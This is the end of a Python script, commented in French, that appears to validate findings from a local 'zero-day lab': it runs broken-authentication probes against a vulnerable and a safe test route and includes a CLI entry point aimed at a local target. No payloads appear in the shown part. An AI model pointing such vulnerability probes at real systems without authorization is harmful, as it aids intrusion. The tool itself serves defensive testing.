        print("--- sonde broken-auth sur /whoami_vuln (doit être CONFIRMÉE) ---")
        verdict, reasoning, _ = probe_broken_auth_route(base_url, vuln_route)
        print(f"  -> {verdict} : {reasoning[:100]}")
        assert verdict == "FAILLE CONFIRMÉE"

        print("--- sonde broken-auth sur /whoami_safe (doit être FAUX POSITIF) ---")
        verdict, reasoning, _ = probe_broken_auth_route(base_url, safe_route)
        print(f"  -> {verdict} : {reasoning[:100]}")
        assert verdict == "FAUX POSITIF"

    print("\n[self-test] OK — les sondes distinguent bien le vulnérable du sain.")


# ---------------------------------------------------------------------------
# Entrée CLI
# ---------------------------------------------------------------------------
def main():
    parser = argparse.ArgumentParser(description="Validateur de preuve du labo zero-day (partie C)")
    parser.add_argument("--url", default="http://127.0.0.1:8000", help="URL de la cible LOCALE")
    parser.add_argument("--fuzzer-in", default=DEFAULT_FUZZER_IN)
    parser.add_argument("--reasoner-in", default=DEFAULT_REASONER_IN)
    parser.add_argument("--out", default=DEFAULT_OUT)
    parser.add_argument("--source", default=DEFAULT_SOURCE,
                        help="code source de la cible (pour résoudre les lignes de B en routes)")
    parser.add_argument("--self-test", action="store_true",
                        help="teste les sondes sur une mini-cible jetable et quitte")
    args = parser.parse_args()

    if args.self_test:
        self_test()
        return

    validator = Validator(args.url)
    validator.run(fuzzer_path=args.fuzzer_in, reasoner_path=args.reasoner_in,
                 source_dir=args.source)
    validator.save(args.out)


if __name__ == "__main__":
    main()
